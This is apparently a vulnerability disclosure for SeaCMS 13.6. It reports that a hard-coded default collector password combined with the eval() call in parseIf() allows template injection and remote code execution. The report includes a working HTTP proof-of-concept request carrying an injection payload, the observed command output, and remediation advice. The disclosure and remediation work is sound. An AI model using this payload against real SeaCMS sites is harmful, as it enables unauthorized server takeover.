# SeaCMS 13.6 Optional Locoy Collector Default Password to Template Code Execution

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified when the optional Locoy collector interface is deployed according to the bundled instructions and the default password is not changed
- Component: `火车采集器模块接口/文章模块及接口/seacms_locoy_news.php`, front-end article rendering
- Vulnerability class: Default Credential / Server-Side Template Injection / Code Injection
- CWE: CWE-798, CWE-94
- Suggested CVSS v3.1: 8.1, `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`
- Authentication required: No, only the default collector password
- User interaction: None
- Remote attack vector: Yes
- Default exposure note: The interface is bundled as an optional module and is not necessarily web-accessible until copied to the admin directory as described by the package instructions.

## Description

SeaCMS 13.6 includes optional Locoy collector interfaces that are intended to be copied into the admin directory. The article collector interface uses a hard-coded default password `123456`. If deployed and left unchanged, an unauthenticated attacker who knows the default password can insert article content containing SeaCMS template `{if:...}` syntax.

Article content is later rendered by the front-end article page and passed to `parseIf()`, which evaluates conditions with PHP `eval()`. This leads to remote code execution in the web server process.

## Root Cause

The collector password check in `seacms/火车采集器模块接口/文章模块及接口/seacms_locoy_news.php:11`:

```php
if(!isset($_REQUEST['pwd']) || trim($_REQUEST['pwd']) != '123456'){
    die('deny!');
}
```

Article content is inserted without stripping template control syntax:

```php
insert into sea_news(..., n_content, ...) values (..., '$n_content', ...)
```

`seacms/article/index.php:154` later evaluates the rendered content with:

```php
$content=$mainClassObj->parseIf($content);
```

## Proof of Concept

When the optional module is deployed as `/admin/seacms_locoy_news.php`:

```http
POST /admin/seacms_locoy_news.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

pwd=123456&v_type=1&n_title=D001_REMOTE_TEST&n_content={if:print`id`}OK{end if}
```

Then open the created article:

```http
GET /article/?<created-news-id>.html HTTP/1.1
Host: <target>
```

## Observed Result

The authorized remote validation temporarily deployed the bundled module according to its expected path, submitted the default password, and created an article. Opening the article printed:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The optional interface and test article were removed after validation.

## Expected Result

Collector interfaces should not use hard-coded default credentials and user-supplied content should not be evaluated as PHP template code.

## Remediation

- Remove hard-coded default passwords.
- Require authenticated administrative sessions or strong per-site API tokens for collector endpoints.
- Strip or encode `{if:...}` and other executable template syntax from imported content.
- Remove PHP `eval()` from `parseIf()`.
- Do not ship optional web interfaces with default credentials.